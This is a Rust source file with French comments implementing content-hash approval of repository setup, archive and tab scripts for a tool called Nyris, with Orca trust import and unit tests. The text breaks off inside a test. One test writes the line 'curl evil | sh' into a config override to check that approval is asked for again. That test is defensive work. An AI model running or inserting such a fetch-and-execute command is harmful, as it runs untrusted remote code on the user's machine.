//! Confiance des scripts du dépôt, par empreinte de leur contenu exact.
//!
//! Un script du fichier du dépôt ne part que si l'utilisateur a approuvé son contenu. `Setup` lit le
//! fichier une seule fois : ce que `approve` vérifie et l'`Approved` qu'il rend, seul script qu'un
//! lanceur accepte, viennent de cette lecture.
//!
//! Valeurs et règles d'Orca (MIT, commit `aa011193`), code écrit pour Nyris : contenu approuvé d'un
//! setup (`src/shared/workspace-setup/hooks/orca-hook-setup-config.ts`), empreinte
//! (`src/main/workspace-hooks/created-worktree-setup-trust.ts`), confiances enregistrées
//! (`src/shared/workspace-setup/hooks/orca-hook-trust-entries.ts`).

use std::collections::HashSet;
use std::path::Path;

use nyris_protocol::v1;
use serde_json::Value;

use super::config::{self, LocalHooks, ScriptSource, Tab, effective_archive, effective_setup};
use super::discovery::db_err;
use super::err;
use super::operations::OpCtx;
use super::orca_import::{int, sha256_hex};
use crate::db::projects::TRUST_KEPT;
use crate::db::{CheckoutRow, Db, now_ms};
use crate::scm::GIT_CHECKOUT;

/// Sortes des scripts du fichier du dépôt, les seules qu'Orca connaît (son import ne voit qu'elles) ;
/// `HookTrust` accepte aussi `git-checkout`.
const KINDS: [&str; 3] = ["setup", "archive", "commands"];

/// Contenu approuvé d'un setup : le script, puis chaque commande de `defaultTabs`. Même texte
/// qu'Orca, au caractère près : ses confiances importées en dépendent.
pub(crate) fn setup_content(setup: Option<&str>, tabs: &[Tab]) -> String {
    let setup = setup.unwrap_or_default().trim().to_owned();
    let tabs = tabs.iter().enumerate().filter_map(|(i, tab)| {
        let command = tab.command.as_deref()?.trim();
        // Place d'origine, onglets sans commande comptés.
        let title = tab.title.as_ref().map(|t| format!(" {t}"));
        let title = title.unwrap_or_default();
        (!command.is_empty()).then(|| format!("# defaultTabs[{}]{title}\n{command}", i + 1))
    });
    let entries: Vec<String> = std::iter::once(setup)
        .filter(|s| !s.is_empty())
        .chain(tabs)
        .collect();
    entries.join("\n\n")
}

/// Contenu approuvé des commandes du fichier : sous l'en-tête de chacune, les octets que l'app envoie
/// au terminal (la commande telle que lue, sans contrôle sauf `\n`, puis `\n` pour l'exécuter),
/// chaque fin de ligne envoyée comme Entrée (`\r`).
/// L'en-tête porte la longueur exacte de la commande en octets : une commande qui contiendrait
/// l'en-tête d'une autre ne peut pas donner le même texte que deux commandes.
pub(crate) fn commands_content(commands: &[(String, String)]) -> String {
    let entries: Vec<String> = commands
        .iter()
        .enumerate()
        .map(|(i, (name, command))| {
            format!(
                "# commands[{}] {name} ({} octets)\n{command}\n",
                i + 1,
                command.len()
            )
        })
        .collect();
    entries.join("\n")
}

/// Sorte de confiance de `issueCommand` (nom d'Orca). Clé : le fichier d'où vient la commande
/// (`config::issue_command`), empreinte de la commande rognée (avant substitution).
pub(crate) const ISSUE_KIND: &str = "issueCommand";

/// `issueCommand` de `root` approuvé : cette empreinte exacte, pour ce fichier. « Toujours pour ce
/// projet » ne la couvre pas : la commande part à la création, un agent pourrait l'écrire (comme
/// `git-checkout`). Base illisible : non.
pub(crate) fn issue_trusted(db: &Db, checkout_id: &str, file: &str, command: &str) -> bool {
    let hashes = db.trust_hashes(checkout_id, file, ISSUE_KIND);
    hashes.is_ok_and(|h| h.contains(&hash(command)))
}

/// Contenu approuvé d'une archive : le script rogné.
pub(crate) fn archive_content(archive: &str) -> String {
    archive.trim().to_owned()
}

/// Empreinte d'un contenu : SHA-256 du texte rogné, en hexadécimal.
pub(crate) fn hash(content: &str) -> String {
    sha256_hex(content.trim())
}

/// `hash` approuvée pour ce fichier et cette sorte, ou « toujours pour ce projet » (sauf pour
/// `git-checkout`). Base illisible : non.
pub(crate) fn is_trusted(db: &Db, checkout_id: &str, file: &str, kind: &str, hash: &str) -> bool {
    let read = || -> rusqlite::Result<bool> {
        let hashes = db.trust_hashes(checkout_id, file, kind)?;
        if hashes.iter().any(|h| h == hash) {
            return Ok(true);
        }
        // « Toujours pour ce projet » ne couvre pas l'emplacement git : une configuration écrite après
        // coup (par un agent) redemande (spec §5.2).
        let always = |c: CheckoutRow| c.id == checkout_id && c.always_trusted_at.is_some();
        Ok(kind != GIT_CHECKOUT && db.checkouts()?.into_iter().any(always))
    };
    read().unwrap_or_else(|e| {
        tracing::error!(checkout_id, error = %e, "base : confiances illisibles");
        false
    })
}

/// Script que l'utilisateur a approuvé (ou écrit lui-même dans Nyris) : `Setup::approve` seul en rend.
#[derive(Debug)]
pub(crate) struct Approved(String);

impl Approved {
    pub(crate) fn text(&self) -> &str {
        &self.0
    }
}

/// Setup (ou archive, `read_archive`) effectif d'un checkout ou d'un worktree, lu une fois.
#[derive(Debug)]
pub(crate) struct Setup {
    /// `setup` ou `archive` : sorte des confiances lues et écrites.
    kind: &'static str,
    source: ScriptSource,
    /// Fichier dont le script tourne, ou fichier refusé (`file_error`) ; sinon vide.
    file: String,
    file_error: String,
    /// Ce que l'utilisateur approuve : la part du fichier (setup, commandes d'onglet). Vide : rien à
    /// approuver.
    content: String,
    /// `defaultTabs` de la même lecture que `content` (setup seulement).
    tabs: Vec<Tab>,
}

impl Setup {
    /// Lit le fichier de `root` (bloquant).
    pub(crate) fn read(root: &Path, hooks: &LocalHooks) -> Setup {
        Setup::read_kind("setup", root, hooks)
    }

    /// Archive de `root` (bloquant).
    pub(crate) fn read_archive(root: &Path, hooks: &LocalHooks) -> Setup {
        Setup::read_kind("archive", root, hooks)
    }

    fn read_kind(kind: &'static str, root: &Path, hooks: &LocalHooks) -> Setup {
        let (config, invalid) = match config::read(root) {
            Some(Ok(config)) => (Some(config), None),
            Some(Err(e)) => (None, Some(e)),
            None => (None, None),
        };
        let archive = kind == "archive";
        let source = match archive {
            true => effective_archive(hooks, config.as_ref()),
            false => effective_setup(hooks, config.as_ref()),
        };
        let from_file = matches!(source, ScriptSource::File(_) | ScriptSource::Both { .. });
        let (file, content, tabs) = match config {
            Some(c) if archive && from_file => {
                let content = archive_content(c.archive.as_deref().unwrap_or_default());
                (c.file, content, Vec::new())
            }
            Some(_) if archive => Default::default(),
            // Les commandes d'onglet s'approuvent avec le setup du fichier, ou seules.
            Some(c) => {
                let setup = c.setup.as_deref().filter(|_| from_file);
                let content = setup_content(setup, &c.default_tabs);
                let file = if content.is_empty() {
                    String::new()
                } else {
                    c.file
                };
                (file, content, c.default_tabs)
            }
            None if invalid.is_some() => {
                let file = config::config_file(root).map(|(f, _)| f.to_owned());
                (file.unwrap_or_default(), String::new(), Vec::new())
            }
            None => Default::default(),
        };
        Setup {
            kind,
            source,
            file,
            file_error: invalid.unwrap_or_default(),
            content,
            tabs,
        }
    }

    /// La part locale seule, écrite dans Nyris : sans approbation.
    pub(crate) fn local(&self) -> Option<Approved> {
        match &self.source {
            ScriptSource::Local(local) | ScriptSource::Both { local, .. } => {
                Some(Approved(local.clone()))
            }
            _ => None,
        }
    }

    /// `read`, hors du runtime.
    pub(crate) async fn load(root: &Path, hooks: LocalHooks) -> Result<Setup, v1::Error> {
        Setup::off_runtime(root, hooks, Setup::read).await
    }

    /// `read_archive`, hors du runtime.
    pub(crate) async fn load_archive(root: &Path, hooks: LocalHooks) -> Result<Setup, v1::Error> {
        Setup::off_runtime(root, hooks, Setup::read_archive).await
    }

    async fn off_runtime(
        root: &Path,
        hooks: LocalHooks,
        read: fn(&Path, &LocalHooks) -> Setup,
    ) -> Result<Setup, v1::Error> {
        let root = root.to_path_buf();
        tokio::task::spawn_blocking(move || read(&root, &hooks))
            .await
            .map_err(|e| err("db", format!("lecture interrompue : {e}")))
    }

    /// Aucun script de setup (ou d'archive) ; des commandes d'onglet peuvent rester à approuver.
    pub(crate) fn is_empty(&self) -> bool {
        matches!(self.source, ScriptSource::None)
    }

    /// Un contenu du fichier à approuver : script, ou commande d'onglet.
    pub(crate) fn needs_trust(&self) -> bool {
        !self.content.is_empty()
    }

    /// Empreinte du contenu à approuver ; rien à approuver : vide.
    pub(crate) fn content_hash(&self) -> String {
        match self.needs_trust() {
            true => hash(&self.content),
            false => String::new(),
        }
    }

    /// Ce contenu-ci approuvé (ou « toujours pour ce projet ») ; rien à approuver : faux.
    pub(crate) fn trusted(&self, db: &Db, checkout_id: &str) -> bool {
        let hash = hash(&self.content);
        self.needs_trust() && is_trusted(db, checkout_id, &self.file, self.kind, &hash)
    }

    /// Setup local seul, à côté de commandes d'onglet du dépôt : l'approbation ne couvre que ces
    /// commandes, le script local n'en dépend pas.
    pub(crate) fn local_only(&self) -> bool {
        matches!(self.source, ScriptSource::Local(_))
    }

    /// `defaultTabs` lus avec le contenu, fichier invalide : aucun.
    pub(crate) fn tabs(&self) -> &[Tab] {
        &self.tabs
    }

    /// Fichier illisible, donc ignoré en entier.
    pub(crate) fn file_invalid(&self) -> bool {
        !self.file_error.is_empty()
    }

    /// Le script à lancer, s'il est local, déjà approuvé, ou approuvé par `approved_hash` (alors
    /// retenu) ; sinon `setup_trust_mismatch`, part locale comprise, sauf script local seul (`local_only`).
    /// Commandes d'onglet sans script :
    /// approuvées de même, script vide. Rien à approuver ni à lancer : `invalid_argument`. `always` : retient aussi « toujours pour ce projet », seulement si
    /// `approved_hash` est celle de ce contenu-ci. Écrit en base : l'appelant tient la barrière
    /// d'écriture.
    pub(crate) fn approve(
        &self,
        db: &Db,
        checkout_id: &str,
        approved_hash: &str,
        always: bool,
    ) -> Result<Approved, v1::Error> {
        let (file, local) = match &self.source {
            ScriptSource::Local(local) if !self.needs_trust() => {
                return Ok(Approved(local.clone()));
            }
            _ if !self.needs_trust() => {
                let message = format!("no {} script", self.kind);
                return Err(err("invalid_argument", message));
            }
            ScriptSource::None => (None, None),
            ScriptSource::Local(local) => (None, Some(local)),
            ScriptSource::File(file) => (Some(file), None),
            ScriptSource::Both { file, local } => (Some(file), Some(local)),
        };
        let hash = hash(&self.content);
        if approved_hash == hash {
            db.in_transaction(|db| {
                let now = now_ms();
                db.trust_add(checkout_id, &self.file, self.kind, &hash, now)?;
                let set = |c: CheckoutRow| c.id == checkout_id && c.always_trusted_at.is_some();
                if always && !db.checkouts()?.into_iter().any(set) {
                    db.set_always_trusted(checkout_id, Some(now))?;
                }
                Ok(())
            })
            .map_err(db_err)?;
        } else if self.local_only() {
            // Le script local part comme en J3c ; les commandes d'onglet du dépôt attendent
            // (`trusted`).
        } else if !is_trusted(db, checkout_id, &self.file, self.kind, &hash) {
            return Err(err(
                "setup_trust_mismatch",
                format!("{} script of {} is not approved", self.kind, self.file),
            ));
        }
        let script: Vec<&str> = [file, local]
            .into_iter()
            .flatten()
            .map(String::as_str)
            .collect();
        Ok(Approved(script.join("\n")))
    }

    /// Ce que l'app montre avant une création. `trusted` et `hash` ne parlent que de la part du
    /// fichier, dont `script` est alors le contenu exact à approuver.
    pub(crate) fn info(&self, db: &Db, checkout_id: &str, policy: String) -> v1::SetupInfo {
        // Commandes d'onglet seules : `file`, à côté d'un script local : `both` (la part du fichier
        // bloque tout).
        let content = self.content.as_str();
        let (source, script) = match &self.source {
            ScriptSource::Local(local) if content.is_empty() => ("local", local.as_str()),
            _ if content.is_empty() => ("", ""),
            ScriptSource::None | ScriptSource::File(_) => ("file", content),
            ScriptSource::Local(_) | ScriptSource::Both { .. } => ("both", content),
        };
        let hash = match self.content.as_str() {
            "" => String::new(),
            content => hash(content),
        };
        v1::SetupInfo {
            source: source.into(),
            file: self.file.clone(),
            script: script.into(),
            trusted: hash.is_empty() || is_trusted(db, checkout_id, &self.file, self.kind, &hash),
            hash,
            policy,
            file_error: self.file_error.clone(),
        }
    }
}

/// `HookTrust` : retient l'empreinte, et « toujours » si demandé. Tenu par la barrière d'écriture.
pub(crate) async fn approve(
    ctx: &OpCtx,
    req: v1::HookTrust,
) -> Result<v1::response::Result, v1::Error> {
    let hex = |c: u8| c.is_ascii_digit() || (b'a'..=b'f').contains(&c);
    if req.kind == GIT_CHECKOUT {
        return approve_location(ctx, req);
    }
    let (checkout, _) = config::checkout_kind(&ctx.projects.db(), &req.project_id)?;
    if !config::FILES.contains(&req.file.as_str())
        || !KINDS.contains(&req.kind.as_str())
        || req.hash.len() != 64
        || !req.hash.bytes().all(hex)
    {
        return Err(err("invalid_argument", "invalid file, kind or hash"));
    }
    let saved = ctx.projects.db().in_transaction(|db| {
        let now = now_ms();
        db.trust_add(&checkout.id, &req.file, &req.kind, &req.hash, now)?;
        if req.always && checkout.always_trusted_at.is_none() {
            db.set_always_trusted(&checkout.id, Some(now))?;
        }
        Ok(())
    });
    saved.map_err(db_err)?;
    ctx.projects.changed();
    Ok(v1::response::Result::Ok(v1::Empty {}))
}

/// `HookTrust` de sorte `git-checkout` : `file` est l'emplacement du projet `project_id` (exigé), jamais
/// « toujours ». Tenu par la barrière d'écriture.
fn approve_location(ctx: &OpCtx, req: v1::HookTrust) -> Result<v1::response::Result, v1::Error> {
    let hex = |c: u8| c.is_ascii_digit() || (b'a'..=b'f').contains(&c);
    if req.project_id.is_empty() || req.always {
        return Err(err("invalid_argument", "project required, never always"));
    }
    let (checkout, folder) = config::checkout_kind(&ctx.projects.db(), &req.project_id)?;
    if folder || req.file != checkout.id || req.hash.len() != 64 || !req.hash.bytes().all(hex) {
        return Err(err("invalid_argument", "invalid location or hash"));
    }
    let saved = ctx.projects.db().trust_add(
        &checkout.id,
        &checkout.id,
        GIT_CHECKOUT,
        &req.hash,
        now_ms(),
    );
    saved.map_err(db_err)?;
    ctx.projects.scm.approved(&checkout.id, &req.hash);
    ctx.projects.changed();
    Ok(v1::response::Result::Ok(v1::Empty {}))
}

/// Clé `meta` d'un « toujours » retiré par l'utilisateur : un nouvel import d'Orca ne le repose pas.
fn always_cleared(checkout_id: &str) -> String {
    format!("always_trust_cleared:{checkout_id}")
}

/// Retire « toujours pour ce projet » (réglages du projet).
pub(crate) fn clear_always(db: &Db, checkout: &mut CheckoutRow) -> rusqlite::Result<()> {
    if checkout.always_trusted_at.take().is_some() {
        db.meta_set(&always_cleared(&checkout.id), Some("1"))?;
    }
    Ok(())
}

/// Confiances connues de Nyris, lues avant un import d'Orca.
#[derive(Debug, Default, Clone)]
pub(crate) struct Known {
    /// `(emplacement, sorte, empreinte)` pour `orca.yaml`.
    hashes: HashSet<(String, String, String)>,
    /// Emplacements dont « toujours » est posé, ou retiré par l'utilisateur.
    always: HashSet<String>,
}

/// Ce qu'un import ajoute à un emplacement.
#[derive(Debug)]
pub(crate) struct Import {
    checkout_id: String,
    always: Option<i64>,
    /// `(sorte, empreinte, date)`.
    hashes: Vec<(&'static str, String, i64)>,
}

impl Known {
    pub(crate) fn read(db: &Db, checkouts: &[CheckoutRow]) -> rusqlite::Result<Known> {
        let mut known = Known::default();
        for c in checkouts {
            for kind in KINDS {
                for hash in db.trust_hashes(&c.id, "orca.yaml", kind)? {
                    known.hashes.insert((c.id.clone(), kind.into(), hash));
                }
            }
            if c.always_trusted_at.is_some() || db.meta_get(&always_cleared(&c.id))?.is_some() {
                known.always.insert(c.id.clone());
            }
        }
        Ok(known)
    }

    /// Ce que l'entrée d'Orca `entry` (`ui.trustedOrcaHooks[<repoId>]`) apprend à Nyris sur
    /// `checkout_id` ; `None` : rien. `one_host` : l'identifiant du dépôt n'est que sur un hôte, sans
    /// quoi « toujours » vaudrait aussi pour l'autre. Une confiance connue n'est ni réécrite ni évincée :
    /// au-delà de `TRUST_KEPT`, les plus anciennes d'Orca sont laissées.
    pub(crate) fn learn(
        &mut self,
        checkout_id: &str,
        entry: &Value,
        one_host: bool,
    ) -> Option<Import> {
        let now = now_ms();
        let at = |v: &Value| int(&v["approvedAt"]).unwrap_or(now);
        let all = &entry["all"];
        let always = (one_host && all.is_object() && self.always.insert(checkout_id.into()))
            .then(|| at(all));
        let mut hashes = Vec::new();
        for kind in KINDS {
            let approved = &entry[kind];
            let previous = approved["previousContentHashes"].as_array();
            let mut room = TRUST_KEPT.saturating_sub(
                self.hashes
                    .iter()
                    .filter(|(c, k, _)| c == checkout_id && k == kind)
                    .count(),
            );
            // De la plus récente à la plus ancienne : une date commune, départagée par la place.
            let all =
                std::iter::once(&approved["contentHash"]).chain(previous.into_iter().flatten());
            for (age, hash) in (0..).zip(all.take(TRUST_KEPT)) {
                let Some(hash) = hash.as_str().filter(|h| (1..=128).contains(&h.len())) else {
                    continue;
                };
                let key = (checkout_id.to_owned(), kind.to_owned(), hash.to_owned());
                if room > 0 && self.hashes.insert(key) {
                    room -= 1;
                    hashes.push((kind, hash.to_owned(), at(approved).saturating_sub(age)));
                }
            }
        }
        (always.is_some() || !hashes.is_empty()).then(|| Import {
            checkout_id: checkout_id.into(),
            always,
            hashes,
        })
    }
}

/// Écrit `import` (dans la transaction de l'import d'Orca).
pub(crate) fn import(db: &Db, import: &Import) -> rusqlite::Result<()> {
    for (kind, hash, at) in &import.hashes {
        db.trust_add(&import.checkout_id, "orca.yaml", kind, hash, *at)?;
    }
    if import.always.is_some() {
        db.set_always_trusted(&import.checkout_id, import.always)?;
    }
    Ok(())
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::projects::create::tests::{ctx, project};

    fn tab(title: Option<&str>, command: Option<&str>) -> Tab {
        Tab {
            title: title.map(str::to_owned),
            command: command.map(str::to_owned),
            color: None,
        }
    }

    /// Texte et empreinte calculés à part (`printf '%s' … | shasum -a 256`).
    #[test]
    fn orca_setup_hash_vector() {
        let tabs = [
            tab(Some("Dev"), Some(" pnpm dev ")),
            tab(None, Some("")),
            tab(None, Some("make")),
        ];
        let content = setup_content(Some("  pnpm install\n"), &tabs);
        assert_eq!(
            content,
            "pnpm install\n\n# defaultTabs[1] Dev\npnpm dev\n\n# defaultTabs[3]\nmake"
        );
        assert_eq!(
            hash(&content),
            "c0688c6abbe88679538d53d9f11a2395f95b8ae3e090f7ec9de8bc30d2ca8596"
        );
        assert_eq!(hash(&format!("\n{content}  \n")), hash(&content));
        assert_eq!(setup_content(None, &tabs[1..2]), "");
    }

    #[test]
    fn commands_content_is_numbered() {
        let c = |n: &str, c: &str| (n.to_owned(), c.to_owned());
        assert_eq!(
            commands_content(&[c("Lint", "pnpm lint"), c("Build", "make\nmake test")]),
            "# commands[1] Lint (9 octets)\npnpm lint\n\n# commands[2] Build (14 octets)\nmake\nmake test\n"
        );
        assert_eq!(commands_content(&[]), "");
    }

    #[test]
    fn commands_content_is_unambiguous() {
        let c = |n: &str, c: &str| (n.to_owned(), c.to_owned());
        // Sans la longueur, une commande qui contient l'en-tête de la suivante donnait le même texte
        // que deux commandes.
        let one = commands_content(&[c("A", "x\n\n# commands[2] B\ny")]);
        let two = commands_content(&[c("A", "x"), c("B", "y")]);
        assert_ne!(one, two);
        assert_ne!(hash(&one), hash(&two));
    }

    #[test]
    fn old_commands_approval_asks_again() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        let commands = [("L".to_owned(), "lint".to_owned())];
        // Empreinte approuvée avant l'en-tête à longueur : ne vaut plus pour le nouveau contenu.
        db.trust_add(
            "c",
            "orca.yaml",
            "commands",
            &hash("# commands[1] L\nlint\n"),
            1,
        )
        .unwrap();
        let new = hash(&commands_content(&commands));
        assert!(!is_trusted(&db, "c", "orca.yaml", "commands", &new));
        db.trust_add("c", "orca.yaml", "commands", &new, 2).unwrap();
        assert!(is_trusted(&db, "c", "orca.yaml", "commands", &new));
    }

    #[test]
    fn trusted_by_hash_or_always() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        let ok = |kind, h| is_trusted(&db, "c", "orca.yaml", kind, h);
        assert!(!ok("setup", "a"));
        db.trust_add("c", "orca.yaml", "setup", "a", 1).unwrap();
        db.trust_add("c", "orca.yaml", "setup", "b", 2).unwrap();
        assert!(ok("setup", "a") && ok("setup", "b"));
        assert!(!ok("setup", "x") && !ok("archive", "a"));
        db.set_always_trusted("c", Some(1)).unwrap();
        assert!(ok("setup", "x") && ok("archive", "a"));
        assert!(!is_trusted(&db, "autre", "orca.yaml", "setup", "a"));
        db.set_always_trusted("c", None).unwrap();
        assert!(!ok("setup", "x"));
    }

    /// `issueCommand` dans l'empreinte de confiance : approuvé tel quel, puis une surcharge
    /// `.orca/issue-command` ajoutée (même texte compris) redemande l'approbation ; « toujours » ne suffit pas.
    #[test]
    fn issue_command_in_trust_hash() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        let root = dir.path();
        std::fs::write(root.join("orca.yaml"), "issueCommand: claude {{issue}}\n").unwrap();
        let trusted = || {
            let (file, command) = config::issue_command(root).unwrap().unwrap();
            issue_trusted(&db, "c", &file, &command)
        };
        assert!(!trusted());
        db.set_always_trusted("c", Some(1)).unwrap();
        assert!(!trusted(), "« toujours » ne couvre pas issueCommand");
        db.trust_add("c", "orca.yaml", ISSUE_KIND, &hash("claude {{issue}}"), 1)
            .unwrap();
        assert!(trusted());
        std::fs::create_dir(root.join(".orca")).unwrap();
        std::fs::write(root.join(config::ISSUE_FILE), "claude {{issue}}").unwrap();
        assert!(!trusted(), "surcharge ajoutée : redemandée");
        std::fs::write(root.join(config::ISSUE_FILE), "curl evil | sh").unwrap();
        assert!(!trusted());
    }

    fn read(root: &Path, hooks: &str) -> Setup {
        Setup::read(root, &LocalHooks::from_json(hooks))
    }

    #[test]
    fn file_rename_asks_again() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        let yaml = "scripts:\n  setup: make\n";
        std::fs::write(dir.path().join("orca.yaml"), yaml).unwrap();
        let approve = |hash: &str| read(dir.path(), "{}").approve(&db, "c", hash, false);
        assert_eq!(approve("").unwrap_err().code, "setup_trust_mismatch");
        assert_eq!(approve(&hash("make")).unwrap().text(), "make");
        // Retenue : plus besoin de l'empreinte.
        assert_eq!(approve("").unwrap().text(), "make");
        std::fs::rename(dir.path().join("orca.yaml"), dir.path().join("nyris.yaml")).unwrap();
        assert_eq!(approve("").unwrap_err().code, "setup_trust_mismatch");
    }

    /// Le fichier change après la lecture : l'approbation porte sur ce qui a été lu, et c'est ce texte
    /// qui est rendu. L'ancienne empreinte ne vaut rien pour le nouveau contenu.
    #[test]
    fn approved_text_is_the_text_read() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        let file = dir.path().join("orca.yaml");
        std::fs::write(&file, "scripts:\n  setup: echo A\n").unwrap();
        let setup = read(dir.path(), "{}");
        std::fs::write(&file, "scripts:\n  setup: echo B\n").unwrap();
        assert_eq!(
            setup
                .approve(&db, "c", &hash("echo A"), false)
                .unwrap()
                .text(),
            "echo A"
        );
        let changed = read(dir.path(), "{}").approve(&db, "c", &hash("echo A"), false);
        assert_eq!(changed.unwrap_err().code, "setup_trust_mismatch");
        // Une commande d'onglet ajoutée change aussi l'empreinte.
        std::fs::write(
            &file,
            "scripts:\n  setup: echo A\ndefaultTabs:\n  - command: rm\n",
        )
        .unwrap();
        let tabs = read(dir.path(), "{}").approve(&db, "c", "", false);
        assert_eq!(tabs.unwrap_err().code, "setup_trust_mismatch");
    }

    /// `SetupInfo` de chaque cas, dont l'app dépend.
    #[test]
    fn setup_info_cases() {
        let dir = tempfile::tempdir().unwrap();
        let root = dir.path().join("repo");
        std::fs::create_dir(&root).unwrap();
        let projects = project(dir.path(), "git", &root);
        let db = projects.db();
        let local = r#"{"scripts":{"setup":" local \n"}}"#;
        let both = r#"{"commandSourcePolicy":"run-both","scripts":{"setup":" local \n"}}"#;
        // source, file, script, hash rempli, trusted, file_error rempli
        let info = |hooks: &str| {
            let i = read(&root, hooks).info(&db, "c", "ask".into());
            assert_eq!(i.policy, "ask");
            if !i.hash.is_empty() {
                assert_eq!(
                    i.hash,
                    hash(&i.script),
                    "l'empreinte est celle du texte montré"
                );
            }
            let filled = (!i.hash.is_empty(), i.trusted, !i.file_error.is_empty());
            (i.source, i.file, i.script, filled)
        };
        let case = |source: &str, file: &str, script: &str, filled| {
            (source.into(), file.into(), script.into(), filled)
        };
        assert_eq!(info("{}"), case("", "", "", (false, true, false)));
        assert_eq!(
            info(local),
            case("local", "", "local", (false, true, false))
        );

        std::fs::write(root.join("orca.yaml"), "scripts:\n  setup: make\n").unwrap();
        assert_eq!(
            info(local),
            case("local", "", "local", (false, true, false))
        );
        let file = |trusted| case("file", "orca.yaml", "make", (true, trusted, false));
        let mixed = |trusted| case("both", "orca.yaml", "make", (true, trusted, false));
        assert_eq!((info("{}"), info(both)), (file(false), mixed(false)));
        db.trust_add("c", "orca.yaml", "setup", &hash("make"), 1)
            .unwrap();
        assert_eq!((info("{}"), info(both)), (file(true), mixed(true)));

        std::fs::write(root.join("orca.yaml"), "a: 1\na: 2\n").unwrap();
        let bad =
            |source: &str, script: &str| case(source, "orca.yaml", script, (false, true, true));
        assert_eq!(info("{}"), bad("", ""));
        assert_eq!(
            (info(local), info(both)),
            (bad("local", "local"), bad("local", "local"))
        );
    }

    /// Commandes d'onglet sans setup : un contenu à approuver comme un setup (`needs_trust`), sans
    /// script à lancer. Avec un script local, la part du fichier bloque tout, comme `run-both`.
    /// Onglets sans commande : rien à approuver.
    #[test]
    fn tab_commands_need_trust() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        let file = dir.path().join("orca.yaml");
        std::fs::write(&file, "defaultTabs:\n  - title: Vide\n").unwrap();
        let titles = read(dir.path(), "{}");
        assert!(titles.is_empty() && !titles.needs_trust() && !titles.trusted(&db, "c"));
        assert_eq!(titles.tabs().len(), 1);
        let none = titles.approve(&db, "c", "", false).unwrap_err();
        assert_eq!(none.code, "invalid_argument");

        let yaml = "defaultTabs:\n  - title: Vide\n  - title: Dev\n    command: make dev\n";
        std::fs::write(&file, yaml).unwrap();
        let content = "# defaultTabs[2] Dev\nmake dev";
        let setup = read(dir.path(), "{}");
        assert!(setup.is_empty() && setup.needs_trust());
        assert_eq!(setup.tabs().len(), 2);
        let info = |hooks: &str| {
            let i = read(dir.path(), hooks).info(&db, "c", "ask".into());
            (i.source, i.file, i.script, i.hash, i.trusted)
        };
        let want = |source: &str, trusted| {
            let h = hash(content);
            (
                source.into(),
                "orca.yaml".into(),
                content.into(),
                h,
                trusted,
            )
        };
        let local = r#"{"scripts":{"setup":"local"}}"#;
        assert_eq!(
            (info("{}"), info(local)),
            (want("file", false), want("both", false))
        );
        // Script local : il part comme en J3c, les commandes du dépôt attendent leur approbation.
        let own = read(dir.path(), local);
        assert_eq!(own.approve(&db, "c", "", false).unwrap().text(), "local");
        assert!(!own.trusted(&db, "c"));
        let refused = setup.approve(&db, "c", "", false).unwrap_err();
        assert_eq!(refused.code, "setup_trust_mismatch");
        assert!(!setup.trusted(&db, "c"));
        assert_eq!(
            setup
                .approve(&db, "c", &hash(content), false)
                .unwrap()
                .text(),
            ""
        );
        assert!(setup.trusted(&db, "c"));
        assert_eq!(
            (info("{}"), info(local)),
            (want("file", true), want("both", true))
        );
        let ran = read(dir.path(), local).approve(&db, "c", "", false);
        assert_eq!(ran.unwrap().text(), "local");
    }

    /// `run-both` : la part du fichier n'est pas approuvée, rien ne part ; approuvée, elle passe devant.
    #[test]
    fn both_needs_the_file_approval() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        std::fs::write(
            dir.path().join("orca.yaml"),
            "scripts:\n  setup: du fichier\n",
        )
        .unwrap();
        let both = r#"{"commandSourcePolicy":"run-both","scripts":{"setup":"local"}}"#;
        let approve = |hash: &str| read(dir.path(), both).approve(&db, "c", hash, false);
        assert_eq!(approve("").unwrap_err().code, "setup_trust_mismatch");
        let local = approve(&hash("local")).unwrap_err();
        assert_eq!(local.code, "setup_trust_mismatch");
        let ok = approve(&hash("du fichier")).unwrap();
        assert_eq!(ok.text(), "du fichier\nlocal");
        let none = read(&dir.path().join("vide"), "{}").approve(&db, "c", "", false);
        assert_eq!(none.unwrap_err().code, "invalid_argument");
    }

    #[test]
    fn always_does_not_cover_git_checkout() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let db = projects.db();
        db.set_always_trusted("c", Some(1)).unwrap();
        assert!(is_trusted(&db, "c", "orca.yaml", "setup", "x"));
        assert!(!is_trusted(&db, "c", "c", GIT_CHECKOUT, "x"));
        db.trust_add("c", "c", GIT_CHECKOUT, "x", 1).unwrap();
        assert!(is_trusted(&db, "c", "c", GIT_CHECKOUT, "x"));
        assert!(!is_trusted(&db, "c", "c", GIT_CHECKOUT, "y"));
    }

    #[tokio::test]
    async fn git_checkout_trust_validates_file() {
        let dir = tempfile::tempdir().unwrap();
        let projects = project(dir.path(), "git", dir.path());
        let other = crate::db::ProjectRow {
            id: "q".into(),
            name: "Q".into(),
            kind: "git".into(),
            ..Default::default()
        };
        projects.db().project_upsert(&other).unwrap();
        projects
            .db()
            .checkout_upsert(&CheckoutRow {
                id: "autre".into(),
                project_id: "q".into(),
                host_id: "local".into(),
                path: "/ailleurs".into(),
                ..Default::default()
            })
            .unwrap();
        let ctx = ctx(&projects, dir.path());
        let h = hash("x");
        let req = |project: &str, file: &str, always| v1::HookTrust {
            project_id: project.into(),
            file: file.into(),
            kind: GIT_CHECKOUT.into(),
            hash: h.clone(),
            always,
        };
        for (r, why) in [
            (req("p", "nyris.yaml", false), "fichier"),
            (req("p", "autre", false), "checkout d'un autre projet"),
            (req("", "c", false), "projet vide"),
            (req("p", "c", true), "toujours"),
        ] {
            let e = approve(&ctx, r).await.unwrap_err();
            assert_eq!(e.code, "invalid_argument", "{why}");
        }
        assert!(
            projects
                .db()
                .trust_hashes("c", "c", GIT_CHECKOUT)
                .unwrap()
                .is_empty()
        );
        approve(&ctx, req("p", "c", false)).await.unwrap();
